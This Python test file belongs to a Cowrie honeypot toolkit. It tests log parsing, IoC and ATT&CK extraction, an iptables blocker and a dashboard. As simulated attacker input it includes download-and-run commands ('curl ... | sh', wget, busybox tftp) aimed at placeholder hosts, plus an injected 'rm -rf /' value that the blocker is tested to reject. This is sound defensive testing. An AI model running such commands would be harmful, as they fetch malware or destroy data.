import ipaddress
import json
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "scripts"))

import ioc_extractor  # noqa: E402
import ips_blocker  # noqa: E402
import log_parser  # noqa: E402

SAMPLE = ROOT / "sample_data" / "cowrie_sample.json"


def write_events(tmp_path, events):
    p = tmp_path / "cowrie.json"
    p.write_text("\n".join(json.dumps(e) for e in events) + "\nnot json\n")
    return p


def ev(eid, session="a1", ip="198.51.100.9", t="2026-01-01T00:00:00+00:00", **kw):
    return {"eventid": eid, "session": session, "src_ip": ip, "timestamp": t, **kw}


def test_parser_groups_sessions_and_skips_bad_lines(tmp_path):
    path = write_events(tmp_path, [
        ev("cowrie.session.connect", protocol="ssh", dst_port=22),
        ev("cowrie.login.failed", username="root", password="root"),
        ev("cowrie.login.success", username="admin", password="admin"),
        ev("cowrie.command.input", input="uname -a"),
        ev("cowrie.session.closed", duration=3.2),
        ev("cowrie.session.connect", session="b2", ip="203.0.113.5", protocol="telnet", dst_port=23),
    ])
    sessions = log_parser.build_sessions(log_parser.read_events([path]))
    assert len(sessions) == 2
    a = sessions.set_index("session").loc["a1"]
    assert a["failed_logins"] == 1 and a["successful_login"]
    assert a["credentials"] == ["root:root", "admin:admin"]
    assert a["commands"] == ["uname -a"]
    assert a["duration"] == 3.2


def test_csv_round_trip(tmp_path):
    sessions = log_parser.build_sessions(log_parser.read_events([SAMPLE]))
    out = tmp_path / "s.csv"
    log_parser.save_sessions(sessions, out)
    back = log_parser.load_sessions(out)
    assert len(back) == len(sessions)
    assert isinstance(back["commands"].iloc[0], list)


def test_ioc_extraction_and_attack_mapping():
    sessions = log_parser.build_sessions(log_parser.read_events([SAMPLE]))
    iocs = ioc_extractor.extract_iocs(sessions)
    ids = {t["id"] for t in iocs["attack_techniques"]}
    assert {"T1110.001", "T1059.004", "T1105", "T1082"} <= ids
    assert "http://192.0.2.50/bins/x.arm7" in iocs["urls"]
    assert any(h["host"] == "192.0.2.77" for h in iocs["url_hosts"])  # URL found inside `curl | sh`
    assert iocs["summary"]["sessions"] == len(sessions)


def test_empty_input(tmp_path):
    path = write_events(tmp_path, [])
    sessions = log_parser.build_sessions(log_parser.read_events([path]))
    assert sessions.empty
    assert ioc_extractor.extract_iocs(sessions)["summary"]["sessions"] == 0


def test_ips_thresholds_and_whitelist(tmp_path):
    events = [ev("cowrie.session.connect", session=f"f{i}", ip="198.51.100.20") for i in range(2)]
    events += [ev("cowrie.login.failed", session="f0", ip="198.51.100.20", username="root", password=str(i)) for i in range(5)]
    events += [ev("cowrie.session.connect", session="d1", ip="203.0.113.7"),
               ev("cowrie.command.input", session="d1", ip="203.0.113.7", input="wget http://192.0.2.1/x")]
    events += [ev("cowrie.login.failed", session="w1", ip="203.0.113.99", username="root", password=str(i)) for i in range(9)]
    events += [ev("cowrie.login.failed", session="p1", ip="10.0.0.5", username="root", password=str(i)) for i in range(9)]
    sessions = log_parser.build_sessions(log_parser.read_events([write_events(tmp_path, events)]))
    wl = [ipaddress.ip_network("203.0.113.99/32")]
    offenders = ips_blocker.select_offenders(sessions, max_failed=5, whitelist=wl)
    assert offenders == {"198.51.100.20": "failed_logins>=5", "203.0.113.7": "payload_download"}


def test_ips_dry_run_does_not_touch_state(tmp_path, capsys):
    state = tmp_path / "blocked.json"
    ips_blocker.main(["--input", str(SAMPLE), "--state", str(state), "--whitelist", str(tmp_path / "none")])
    assert not state.exists()
    assert "DRY RUN: iptables" in capsys.readouterr().out


def test_dashboard_api(tmp_path, monkeypatch):
    (tmp_path / "iocs.json").write_text(json.dumps({"summary": {"sessions": 3}}))
    sys.path.insert(0, str(ROOT / "dashboard"))
    import app as dashboard
    monkeypatch.setattr(dashboard, "DATA", tmp_path)
    client = dashboard.app.test_client()
    assert client.get("/api/iocs").get_json()["summary"]["sessions"] == 3
    assert client.get("/api/blocked").get_json() == {}
    assert client.get("/").status_code == 200


def test_ips_apply_reasserts_old_blocks(tmp_path, monkeypatch):
    calls = []
    monkeypatch.setattr(ips_blocker, "block", lambda ip, apply: calls.append(ip) or True)
    state = tmp_path / "blocked.json"
    state.write_text(json.dumps({"198.51.100.250": {"reason": "old", "blocked_at": "x"}}))
    ips_blocker.main(["--input", str(SAMPLE), "--state", str(state),
                      "--whitelist", str(tmp_path / "none"), "--apply"])
    saved = json.loads(state.read_text())
    assert calls[0] == "198.51.100.250"          # old block re-applied after a reboot
    assert len(saved) > 1 and "198.51.100.250" in saved


def test_attack_rules_avoid_false_positives():
    def ids(*cmds):
        row = {"failed_logins": 0, "successful_login": False, "commands": list(cmds)}
        return ioc_extractor.techniques_for_session(row)
    assert "T1033" in ids("whoami")
    assert "T1033" in ids("cd /tmp; id")
    assert "T1033" not in ids("wget http://192.0.2.1/w -O w", "docker ps --id")
    assert "T1105" in ids("wget http://192.0.2.1/x")


def test_ips_skips_ipv6_and_bad_whitelist_lines(tmp_path):
    wl = tmp_path / "wl.txt"
    wl.write_text("not-an-ip\n203.0.113.99/32  # me\n")
    nets = ips_blocker.load_whitelist(wl)
    assert [str(n) for n in nets] == ["203.0.113.99/32"]
    events = [ev("cowrie.login.failed", session="v6", ip="2001:db8::1", username="root", password=str(i)) for i in range(9)]
    sessions = log_parser.build_sessions(log_parser.read_events([write_events(tmp_path, events)]))
    assert ips_blocker.select_offenders(sessions, 5, nets) == {}


def test_credentials_kept_in_time_order(tmp_path):
    path = write_events(tmp_path, [
        ev("cowrie.login.failed", t="2026-01-01T00:00:01+00:00", username="root", password="a"),
        ev("cowrie.login.success", t="2026-01-01T00:00:02+00:00", username="admin", password="admin"),
        ev("cowrie.login.failed", t="2026-01-01T00:00:03+00:00", username="root", password="b"),
    ])
    s = log_parser.build_sessions(log_parser.read_events([path]))
    assert s["credentials"].iloc[0] == ["root:a", "admin:admin", "root:b"]


# --- IPS lifecycle -----------------------------------------------------------------------

def test_fetch_detection_uses_word_boundaries(tmp_path):
    events = [ev("cowrie.command.input", session="c1", ip="198.51.100.30", input="cat /var/log/securl.log"),
              ev("cowrie.command.input", session="c2", ip="198.51.100.31", input="cd /tmp; busybox tftp -g 192.0.2.1")]
    sessions = log_parser.build_sessions(log_parser.read_events([write_events(tmp_path, events)]))
    assert ips_blocker.select_offenders(sessions, 5, []) == {"198.51.100.31": "payload_download"}


def test_released_ip_needs_new_activity_to_be_reblocked(tmp_path):
    events = [ev("cowrie.command.input", session="old", ip="198.51.100.40", t="2026-01-01T00:00:00+00:00",
                 input="wget http://192.0.2.1/x")]
    sessions = log_parser.build_sessions(log_parser.read_events([write_events(tmp_path, events)]))
    released = {"198.51.100.40": "2026-01-02T00:00:00+00:00"}
    assert ips_blocker.select_offenders(sessions, 5, [], released) == {}

    events.append(ev("cowrie.command.input", session="new", ip="198.51.100.40", t="2026-01-03T00:00:00+00:00",
                     input="curl http://192.0.2.1/y | sh"))
    sessions = log_parser.build_sessions(log_parser.read_events([write_events(tmp_path, events)]))
    assert ips_blocker.select_offenders(sessions, 5, [], released) == {"198.51.100.40": "payload_download"}


def _fake_iptables(monkeypatch):
    """Stand-in for iptables that keeps rules in a set, so apply paths run without root."""
    rules: set[str] = set()

    def run(cmd, **_):
        action, ip = cmd[2], cmd[5]
        rc = 0
        if action == "-C":
            rc = 0 if ip in rules else 1
        elif action == "-A":
            rules.add(ip)
        elif action == "-D":
            rc = 0 if ip in rules else 1
            rules.discard(ip)
        return type("R", (), {"returncode": rc})()

    monkeypatch.setattr(ips_blocker.subprocess, "run", run)
    return rules


def test_unblock_and_list(tmp_path, monkeypatch, capsys):
    rules = _fake_iptables(monkeypatch)
    state = tmp_path / "blocked.json"
    rules.add("198.51.100.50")
    state.write_text(json.dumps({"198.51.100.50": {"reason": "x", "blocked_at": "2026-01-01T00:00:00+00:00"}}))

    ips_blocker.main(["--list", "--state", str(state)])
    assert "198.51.100.50" in capsys.readouterr().out

    ips_blocker.main(["--unblock", "198.51.100.50", "--state", str(state)])  # dry run
    assert json.loads(state.read_text()) != {} and "198.51.100.50" in rules

    ips_blocker.main(["--unblock", "198.51.100.50", "--state", str(state), "--apply"])
    assert json.loads(state.read_text()) == {}
    assert "198.51.100.50" not in rules
    assert "198.51.100.50" in json.loads((tmp_path / "released.json").read_text())


def test_unblock_rejects_non_ip(tmp_path):
    import pytest
    with pytest.raises(SystemExit):
        ips_blocker.main(["--unblock", "1.2.3.4; rm -rf /", "--state", str(tmp_path / "b.json"), "--apply"])


def test_expire_days_releases_old_blocks_only(tmp_path, monkeypatch):
    rules = _fake_iptables(monkeypatch)
    state = tmp_path / "blocked.json"
    state.write_text(json.dumps({
        "198.51.100.60": {"reason": "x", "blocked_at": "2020-01-01T00:00:00+00:00"},
        "198.51.100.61": {"reason": "x", "blocked_at": "2999-01-01T00:00:00+00:00"},
    }))
    empty = write_events(tmp_path, [])
    ips_blocker.main(["--input", str(empty), "--state", str(state), "--whitelist", str(tmp_path / "none"),
                      "--expire-days", "30", "--apply"])
    assert set(json.loads(state.read_text())) == {"198.51.100.61"}
    assert rules == {"198.51.100.61"}
    assert "198.51.100.60" in json.loads((tmp_path / "released.json").read_text())


# --- IoCs, feed, report, dashboard -------------------------------------------------------

def test_timeline_is_continuous():
    sessions = log_parser.build_sessions(log_parser.read_events([SAMPLE]))
    tl = ioc_extractor.extract_iocs(sessions)["timeline"]
    assert sum(t["sessions"] for t in tl) == len(sessions)
    assert any(t["sessions"] == 0 for t in tl)  # gaps are filled, not skipped


def test_feed_csv(tmp_path):
    import csv
    sessions = log_parser.build_sessions(log_parser.read_events([SAMPLE]))
    iocs = ioc_extractor.extract_iocs(sessions)
    out = tmp_path / "feed.csv"
    n = ioc_extractor.write_feed(iocs, out)
    rows = list(csv.DictReader(out.open()))
    assert len(rows) == n
    types = {r["type"] for r in rows}
    assert {"ipv4", "url", "sha256"} <= types


def test_sessions_json_round_trip(tmp_path):
    sessions = log_parser.build_sessions(log_parser.read_events([SAMPLE]))
    out = tmp_path / "s.json"
    log_parser.save_sessions(sessions, out)
    back = log_parser.load_sessions(out)
    assert ioc_extractor.extract_iocs(back)["summary"] == ioc_extractor.extract_iocs(sessions)["summary"]


def test_report_renders_and_defangs(tmp_path):
    import report
    sessions = log_parser.build_sessions(log_parser.read_events([SAMPLE]))
    md = report.render(ioc_extractor.extract_iocs(sessions), {"198.51.100.10": {"reason": "r", "blocked_at": "t"}}, "T")
    assert md.startswith("# T")
    assert "hxxp://192[.]0[.]2[.]50/bins/x.arm7" in md
    assert "http://192.0.2.50" not in md
    assert "[T1105](https://attack.mitre.org/techniques/T1105/)" in md
    assert "## Blocked IPs" in md
    assert "No sessions" in report.render(ioc_extractor.extract_iocs(sessions.iloc[0:0]), {}, "T")


def test_report_cli_needs_iocs(tmp_path):
    import pytest

    import report
    with pytest.raises(SystemExit):
        report.main(["--iocs", str(tmp_path / "missing.json")])


def test_dashboard_reports_corrupt_file(tmp_path, monkeypatch):
    (tmp_path / "iocs.json").write_text('{"summary": ')  # e.g. read mid-write
    sys.path.insert(0, str(ROOT / "dashboard"))
    import app as dashboard
    monkeypatch.setattr(dashboard, "DATA", tmp_path)
    r = dashboard.app.test_client().get("/api/iocs")
    assert r.status_code == 503 and "error" in r.get_json()
    assert dashboard.app.test_client().get("/static/d3.v7.min.js").status_code == 200


def test_duration_ms_from_newer_cowrie(tmp_path):
    path = write_events(tmp_path, [
        ev("cowrie.session.connect", session="n1"),
        ev("cowrie.session.closed", session="n1", duration_ms=45886),
        ev("cowrie.session.connect", session="o1"),
        ev("cowrie.session.closed", session="o1", duration=3.2),
        ev("cowrie.session.connect", session="x1"),
    ])
    s = log_parser.build_sessions(log_parser.read_events([path])).set_index("session")
    assert s.loc["n1", "duration"] == 45.886
    assert s.loc["o1", "duration"] == 3.2
    assert s.loc["x1", "duration"] is None or pd_isna(s.loc["x1", "duration"])


def pd_isna(v):
    import pandas as pd
    return pd.isna(v)
